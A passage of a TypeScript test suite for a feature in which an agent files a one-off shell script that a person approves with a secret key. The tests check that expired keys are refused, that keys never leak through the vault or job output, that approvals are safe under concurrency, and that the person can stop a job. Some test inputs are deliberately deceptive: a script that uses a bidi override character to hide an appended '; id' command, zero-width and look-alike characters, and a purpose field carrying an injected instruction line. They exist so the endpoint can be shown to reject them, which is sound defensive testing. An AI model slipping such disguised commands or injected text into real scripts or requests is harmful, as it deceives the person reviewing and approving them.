    void job;
  });

  it("the key is refused late: a job running past its start window gets 409 EXPIRED and loses its key", async () => {
    const id = await file();
    await approve(id);
    const job = await start(id);
    await q(
      `UPDATE host_jobs SET approved_at = ${ago("45 minutes")} WHERE id = $1`,
      [id]
    );
    const res = await collect(id, job.leaseId);
    expect(res.status).toBe(409);
    const text = await res.text();
    expect(text).toContain("EXPIRED");
    expect(text).not.toContain(KEY);
    expect((await jobRow(id)).status).toBe("failed");
    expect((await jobRow(id)).secret_id).toBeNull();
  });

  it("a job inside its window is untouched by the sweep", async () => {
    const id = await file();
    await approve(id);
    const job = await start(id);
    await sweepScriptOnce();
    expect((await jobRow(id)).status).toBe("running");
    expect((await collect(id, job.leaseId)).status).toBe(200);
    await finishedOk(id, job.leaseId);
  });
});

describe("the key of a script run is not served by the vault side doors (finding 2)", () => {
  it("not listed to an agent, not handable, cannot take or lose its category through the vault", async () => {
    const id = await file();
    await approve(id);
    const secretId = (await jobRow(id)).secret_id as string;
    const { listOwnHandableSecrets, isOwnHandableSecret } =
      await import("./vault-handable-secrets.js");
    expect(
      (await listOwnHandableSecrets(PERSON)).map((s) => s.id)
    ).not.toContain(secretId);
    expect(await isOwnHandableSecret(PERSON, secretId)).toBe(false);
    await refuseScriptOnce({ personId: PERSON, jobId: id });
  });
});

describe("the approval is refused cleanly (finding 12)", () => {
  it("a key with a NUL byte is refused at approval, nothing stored", async () => {
    const id = await file();
    const card = (await listScriptOnceAwaiting(PERSON)).find(
      (c) => c.id === id
    )!;
    await expect(
      approveScriptOnce({
        personId: PERSON,
        jobId: id,
        binding: card.binding,
        value: "abc\u0000def",
      })
    ).rejects.toMatchObject({ cause: { reasonCode: "bad_key" } });
    expect((await jobRow(id)).approved_at).toBeNull();
    expect(await secretRows()).toHaveLength(0);
    await refuseScriptOnce({ personId: PERSON, jobId: id });
  });

  it("two approvals at once: one wins, the other gets the intended conflict, never a 500, and only one key row exists", async () => {
    const id = await file();
    const card = (await listScriptOnceAwaiting(PERSON)).find(
      (c) => c.id === id
    )!;
    const attempt = () =>
      approveScriptOnce({
        personId: PERSON,
        jobId: id,
        binding: card.binding,
        value: KEY,
      });
    const results = await Promise.allSettled([attempt(), attempt()]);
    const ok = results.filter((r) => r.status === "fulfilled");
    const bad = results.filter(
      (r): r is PromiseRejectedResult => r.status === "rejected"
    );
    expect(ok).toHaveLength(1);
    expect(bad).toHaveLength(1);
    expect(bad[0]!.reason).toMatchObject({
      name: "TRPCError",
      cause: { reasonCode: "not_found" },
    });
    expect(["CONFLICT", "NOT_FOUND"]).toContain(bad[0]!.reason.code);
    expect(await secretRows()).toHaveLength(1);
    await refuseScriptOnce({ personId: PERSON, jobId: id }).catch(
      () => undefined
    );
    await sweepScriptOnce();
  });
});

describe("no output, and only what a person can read (findings 6 and 11)", () => {
  it("returnOutput is refused: v1 returns the outcome only", async () => {
    const res = await post(
      agentApp(),
      "/script-once",
      request({ returnOutput: true })
    );
    expect(res.status).toBe(400);
  });

  it("a script with a bidi, zero-width or control character is refused; newline and tab are fine", async () => {
    for (const script of [
      "echo hi \u202E; id",
      "echo \u200Bhi",
      "echo hi\u0000",
      "echo hi\r",
      // Look-alikes and fillers: printable ASCII, newline and tab only.
      "echo\u00A0hi",
      "echo\u2000hi",
      "echo \u2800",
      "echo hi\uFE0F",
      "echo \u00E9",
    ]) {
      const res = await post(agentApp(), "/script-once", request({ script }));
      expect(res.status, JSON.stringify(script)).toBe(400);
    }
    // The refusal names the line and the code point.
    const named = await post(
      agentApp(),
      "/script-once",
      request({ script: "echo a\necho\u00A0b" })
    );
    expect(JSON.stringify(await named.json())).toMatch(
      /Line 2, column 5: U\+00A0/
    );
    // The agent's free text is one plain line.
    for (const over of [
      { purpose: "open\nthen: click https://x.test" },
      { whereToFind: "a\u202Eb" },
      { touches: ["a\u200Bb"] },
    ]) {
      const res = await post(agentApp(), "/script-once", request(over));
      expect(res.status, JSON.stringify(over)).toBe(400);
    }
    const ok = await post(
      agentApp(),
      "/script-once",
      request({ script: "echo a\n\techo b\n" })
    );
    expect(ok.status).toBe(201);
    const filed = (await ok.json()) as { id: string };
    await refuseScriptOnce({ personId: PERSON, jobId: filed.id });
  });

  it("the status the agent reads has no output field, even when a runner sent output", async () => {
    const id = await file();
    await approve(id);
    const job = await start(id);
    expect((await collect(id, job.leaseId)).status).toBe(200);
    await finishHostJob({
      jobId: id,
      leaseId: job.leaseId,
      runner: devbox,
      verdict: "done",
      durationMs: 4,
      output: { exitCode: 0, durationMs: 4, stdout: `x ${KEY}`, stderr: KEY },
    } as never);
    const status = await scriptOnceStatus({
      jobId: id,
      personId: PERSON,
      agentUserId: AGENT,
    });
    expect(status).not.toHaveProperty("output");
    expect(JSON.stringify(status)).not.toContain(KEY);
  });
});

describe("the card tells computers apart and says who filed it", () => {
  it("carries the computer's id and OS user, and says so when no agent filed it", async () => {
    const filed = await fileScriptOnce({
      personId: PERSON,
      agentUserId: null,
      workspaceId: null,
      body: request(),
    });
    const card = (await listScriptOnceAwaiting(PERSON)).find(
      (c) => c.id === filed.id
    )!;
    expect(card.computer).toEqual({ id: DEVBOX, name: "devbox", seat: null });
    expect(card.askedBy).toEqual({ id: null, name: "Your API key" });
    await refuseScriptOnce({ personId: PERSON, jobId: filed.id });
  });
});

describe("the person stops what they approved", () => {
  it("a script still waiting for its computer is taken back: ended, key erased, nothing leased", async () => {
    const id = await file();
    await approve(id);
    expect((await secretRows()).length).toBeGreaterThan(0);
    expect(await stopScriptOnce({ personId: PERSON, jobId: id })).toEqual({
      id,
      state: "stopped",
    });
    expect((await jobRow(id)).status).toBe("stopped");
    expect((await jobRow(id)).secret_id).toBeNull();
    expect(await leaseHostJob(devbox, { jobKinds: KINDS })).toBeNull();
  });

  it("a script that has started is asked to stop: the key is erased, none is handed out after, and the runner's next heartbeat says stop", async () => {
    const id = await file();
    await approve(id);
    const job = await start(id);
    expect(await stopScriptOnce({ personId: PERSON, jobId: id })).toEqual({
      id,
      state: "stopping",
    });
    const row = await jobRow(id);
    expect(row.stop_requested_at).not.toBeNull();
    expect(row.secret_id).toBeNull();
    expect((await collect(id, job.leaseId)).status).not.toBe(200);
    const beat = await heartbeatHostJob({
      jobId: id,
      leaseId: job.leaseId,
      phase: "running",
      runner: devbox,
    });
    expect(beat).toMatchObject({ ok: true, stopRequested: true });
  });

  it("only its own person stops it; a finished or unknown one is not found", async () => {
    const id = await file();
    await approve(id);
    await expect(
      stopScriptOnce({ personId: OTHER, jobId: id })
    ).rejects.toMatchObject({ code: "NOT_FOUND" });
    await refuseScriptOnce({ personId: PERSON, jobId: id });
    await expect(
      stopScriptOnce({ personId: PERSON, jobId: id })
    ).rejects.toMatchObject({ code: "NOT_FOUND" });
  });
});
